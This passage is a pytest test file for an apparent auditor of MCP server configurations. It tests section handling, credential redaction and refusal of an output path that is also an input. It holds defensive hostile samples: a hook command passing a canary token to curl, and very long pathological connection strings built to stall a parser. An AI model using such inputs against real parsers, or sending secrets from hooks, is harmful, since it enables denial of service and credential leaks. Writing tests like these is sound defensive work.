    found, properties = json.loads(outs["json"]), json.loads(outs["sarif"])["runs"][0]["properties"]
    assert found["result"] == "CLEAN" and "api" in [row["id"] for row in found["rows"]]
    assert {item["section"]: item["count"] for item in found["sections_not_audited"]} == sections
    assert found["counts"]["not_mcp_servers"] == properties["not_mcp_servers"] == sum(sections.values())
    assert properties["sections_not_audited"] == found["sections_not_audited"] and f"In `{file}`, {text}." in outs["markdown"]


@pytest.mark.parametrize("name", sorted(mcp.OTHER_SECTIONS))
def test_the_same_command_is_told_in_a_known_section_and_stops_the_run_elsewhere(tmp_path, name):
    for top, code in ((name, 0), (name + "x", 5)):
        for node in ({"a": {"command": "npx", "args": ["p"]}}, [{"url": "https://a.example.test"}]):
            assert run(["--mcp", str(write(tmp_path, "c.json", {**GOOD, top: node}))])[0] == code
    assert run(["--mcp", str(write(tmp_path, "c.json", {**GOOD, "deep": {name: {"a": {"command": "npx"}}}}))])[0] == 5  # only at the top level


@pytest.mark.parametrize("block", ["mcpServers", "mcp_servers", "servers", "context_servers", "mcp.servers", "MCPSERVERS"])
def test_a_server_block_inside_another_section_is_never_passed_over(tmp_path, block):
    for inside in ({"a": {"command": "npx"}}, {"a": {"cmd": "npx"}}, ["npx"], "./servers.json"):
        path = write(tmp_path, "c.json", {**GOOD, "hooks": {"x": [{block: inside}]}})
        assert run(["--mcp", str(path)])[0] == 5
    assert run(["--mcp", str(write(tmp_path, "c.json", {**GOOD, "hooks": {"x": [{block: {}}]}}))])[0] == 0


def test_a_table_of_prompts_is_known_only_beside_opencode_servers(tmp_path):
    prompts, servers = {"command": {"url": {"template": "x"}}}, {"mcp": {"api": {"type": "local", "command": ["node"]}}}
    for document, code in (({**servers, **prompts}, 0), ({**GOOD, **prompts}, 5), ({**servers, "command": {"path": "npx"}}, 5),
                           ({**servers, "command": "npx"}, 5), ({**servers, **prompts, "url": "https://a.example.test"}, 5)):
        assert run(["--mcp", str(write(tmp_path, "c.json", document))])[0] == code, document


def test_a_run_that_audits_nothing_is_refused_and_says_what_stood_there(tmp_path):
    hooks = {"version": 1, "hooks": {"stop": [{"command": "./a.sh"}, {"command": "./b.sh"}]}}
    folder = tmp_path / "cursor"
    folder.mkdir()
    write(folder, "hooks.json", hooks)
    for form in ("json", "markdown", "sarif"):
        assert run(["--mcp", str(folder), "--format", form]) == (3, "", "AUDIT_REFUSED NOTHING_TO_AUDIT (not MCP servers, not audited: hooks 2)\n")
    write(folder, "mcp.json", GOOD)
    code, out, _err = run(["--mcp", str(folder)])
    found = json.loads(out)
    assert code == 0 and found["result"] == "CLEAN" and found["files_not_audited"] == ["hooks.json"]
    assert found["sections_not_audited"] == [{"count": 2, "section": "hooks", "source": "hooks.json"}]


@pytest.mark.parametrize("section", [
    {"lsp": {"a": {"command": "x", "env": {"API_KEY": CANARY}}}}, {"lsp": {"a": {"settings": {"apiKey": CANARY}}}},
    {"extraKnownMarketplaces": {"a": {"source": {"url": "https://a.example.test", "headers": {"Authorization": CANARY}}}}},
    {"hooks": [{"command": f"curl --token {CANARY}"}]}, {"author": {"url": f"https://u:{CANARY}@a.example.test"}},
])
def test_a_credential_in_another_section_is_withheld_from_names(tmp_path, section):
    path = write(tmp_path, "c.json", {"mcpServers": {CANARY: {"command": "node"}}, **section})
    for form in ("json", "markdown", "sarif"):
        code, out, err = run(["--mcp", str(path), "--format", form])
        assert code == 0 and CANARY not in out + err


@pytest.mark.parametrize("value", [
    "Server=db;Password={env:DB_PASS}", "Server=db;Password={file:./p}", "Server=db;Password={{DB_PASS}}", 'Server=db;Password="${P}"', "Server=db;Pwd={${P}}",
    "const token = process.env.TOKEN; require('x')", "Endpoint=sb://a.example.test/;SharedAccessKeyName=Root", "SharedAccessKeyName=Root;x=1",
    "Server=db;passwordPolicy=strict", "passwordPolicy=strict;a=b", "max_tokens=4096;temperature=0", "PWD=/tmp;HOME=/x", "pwd=C:\\x;home=y",
    "Pwd={{P}};Host={SQL Server}", "Pwd={${P}};Host={SQL Server};Mode=x",
])
def test_a_text_that_holds_no_stored_password_is_clean(value):
    assert found_in({"command": "x", "env": {"C": "mode=a;echo;pass=ab12cd"}}) == (set(), set())  # no known name, and one part is no ``name=value``
    bare = [] if value.startswith(("Shared", "password", "max_")) else [{"args": [value]}]  # as an argument ``NAME=value`` its name alone decides
    for entry in ({"env": {"C": value}}, {"args": ["--c=" + value]}, {"args": ["-e", "C=" + value]}, *bare):
        assert NAMED not in found_in({"command": "x", **entry})[0], entry


@pytest.mark.parametrize("text, password", [
    ("Server=db;Pwd={ab;cd12ef}", "ab;cd12ef"), ('Server=db;Pass' 'word="ab;cd12ef"', "ab;cd12ef"), ("Server=db;Pass" "word='ab;cd12ef';Mode=x", "ab;cd12ef"),
    ("Driver={SQL Server};Pwd={a}};b12};X=1", "a};b12"), ('User Id=u;Password="a"";b12"', 'a";b12'), ("Server=db;PWD=/ab12cd", "/ab12cd"),
    ("Host=h;Password=ab12cd;", "ab12cd"), ("AccountName=a;AccountKey=ab12cd==", "ab12cd=="), ("Endpoint=sb://a.example.test/;SharedAccessKey=ab12cd", "ab12cd"),
    ('Pass' 'word="ab12cd;Server=db', "ab12cd"), ("Password=ab12cd;Mode=x", "ab12cd"),
])
def test_the_whole_password_of_a_connection_string_is_found_and_withheld(tmp_path, text, password):
    for entry in ({"env": {"C": text}}, {"args": ["--cs=" + text]}):
        assert NAMED in found_in({"command": "x", **entry})[0]
        path = write(tmp_path, "c.json", {"mcpServers": {password: {"command": "node"}, "holder": {"command": "x", **entry}}})
        assert "NAME_WITHHELD" in [row["id"] for row in json.loads(run(["--mcp", str(path)])[1])["rows"]]


HOSTILE = [("Server=" + "a={x;" * 200000 + "}z"), ("Server=a;" + "a={x;" * 9000 + "}}" * 20000 + "z"), ("Server=a;" + 'a="x;' * 200000), (";=" * 400000),
           ("Server=" + "\"" * 90000), ("Server=a;" + "=" * 400000), ("Server=a;x" + " " * 400000 + "=b")]


@pytest.mark.parametrize("number", range(len(HOSTILE)))
def test_a_hostile_connection_string_is_read_quickly(number):
    import time

    start = time.process_time()
    audit({"command": "x", "env": {"C": HOSTILE[number]}})
    assert time.process_time() - start < 10


def test_a_windows_path_with_two_slashes_is_a_program():
    row, findings = audit({"command": "C://nodejs/node.exe", "args": ["s.js"]})
    assert findings == [] and row["launcher"] == "node"
    assert classes(audit({"url": "C://nodejs/mcp"})[1]) == {("MALFORMED_URL", None)}


def test_a_template_reference_is_a_reference_in_an_address():
    for url in ("{{BASE_URL}}/mcp", "{{BASE_URL}}", "https:" + "//{{HOST}}/mcp", "https://u:{{PASS}}@a.example.test/mcp"):
        assert audit({"url": url})[1] == [], url
    assert audit({"command": "x", "env": {"API_KEY": "{{KEY}}"}})[1] == []
    assert NAMED in found_in({"command": "x", "env": {"API_KEY": "{{KEY}}" + "hunter2"}})[0]


# --- 1.0.1: the file named with --output is never one of the inputs ---

SERVERS = {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}}
DECLARED = {"schema": "access-path-declaration/v1", "name": "k", "tier": "read"}


def _standing(folder):
    """Every name below ``folder`` with the file behind it and its bytes: equal before and after means nothing was written or removed."""
    return {str(p): (p.lstat().st_ino, p.lstat().st_mtime_ns, p.read_bytes() if p.is_file() else None) for p in folder.rglob("*")}


def _inputs(tmp_path):
    for name in ("servers", "declared"):
        (tmp_path / name).mkdir()
    write(tmp_path, "servers/in.json", SERVERS)
    write(tmp_path, "servers/second.json", SERVERS)
    write(tmp_path, "declared/in.json", DECLARED)
    write(tmp_path, "tiers.json", {"a": "T1"})


@pytest.mark.parametrize("options, own", [
    (["--mcp", "servers/in.json"], "servers/in.json"), (["--mcp", "servers"], "servers/in.json"),
    (["--mcp", "servers/in.json", "--mcp", "servers/second.json"], "servers/second.json"),
    (["--declarations", "declared/in.json"], "declared/in.json"), (["--declarations", "declared"], "declared/in.json"),
    (["--mcp", "servers", "--declarations", "declared", "--tiers", "tiers.json"], "tiers.json"),
])
@pytest.mark.parametrize("form", ["same", "relative", "absolute", "folder link", "link", "hard link", "other case"])
def test_an_output_that_is_an_input_is_refused_and_nothing_changes(tmp_path, monkeypatch, options, own, form):
    _inputs(tmp_path)
    monkeypatch.chdir(tmp_path)
    own = Path(own)
    typed = {"same": own, "relative": Path("servers/../declared/..") / own, "absolute": tmp_path / own, "folder link": "way" / own,
             "link": Path("other.json"), "hard link": Path("other.json"), "other case": own.with_name(own.name.upper())}[form]
    if form == "folder link":
        Path("way").symlink_to(tmp_path, target_is_directory=True)
    elif form == "link":
        typed.symlink_to(own)
    elif form == "hard link" or form == "other case" and not typed.exists():  # a disk that heeds case: a second name for the file does the same
        typed.hardlink_to(own)
    before = _standing(tmp_path)
    code, out, err = run([*options, "--today", TODAY, "--output", str(typed)])
    assert (code, out) == (2, "") and err == "USAGE_OUTPUT_IS_INPUT: the file named with --output is also an input; nothing was written\n"
    assert _standing(tmp_path) == before


@pytest.mark.parametrize("option", ["--mcp", "--declarations", "--tiers"])
def test_the_real_file_behind_a_linked_input_is_an_input(tmp_path, option):
    _inputs(tmp_path)
    real = tmp_path / {"--mcp": "servers/in.json", "--declarations": "declared/in.json", "--tiers": "tiers.json"}[option]
    (tmp_path / "links").mkdir()
    link = tmp_path / "links/in.json"
    link.symlink_to(real)
    before = _standing(tmp_path)
    for given in [link] if option == "--tiers" else [link, link.parent]:  # the link itself, and a folder that holds it
        code, _, err = run(["--mcp", str(tmp_path / "servers/second.json"), option, str(given), "--output", str(real)])
        assert code == 2 and err.startswith("USAGE_OUTPUT_IS_INPUT: ")
        assert _standing(tmp_path) == before


def test_a_file_that_is_no_input_is_still_replaced(tmp_path):
    _inputs(tmp_path)
    same_bytes, beside = write(tmp_path, "copy.json", SERVERS), tmp_path / "servers/notes.txt"
    beside.write_text("old", encoding="utf-8")
    for target in (same_bytes, beside, tmp_path / "servers/new.json"):  # a copy, a file the folder does not bring in, and a new one
        assert run(["--mcp", str(tmp_path / "servers"), "--today", TODAY, "--output", str(target)])[::2] == (0, "")
        assert json.loads(target.read_text(encoding="utf-8"))["schema"] == census.SCHEMA
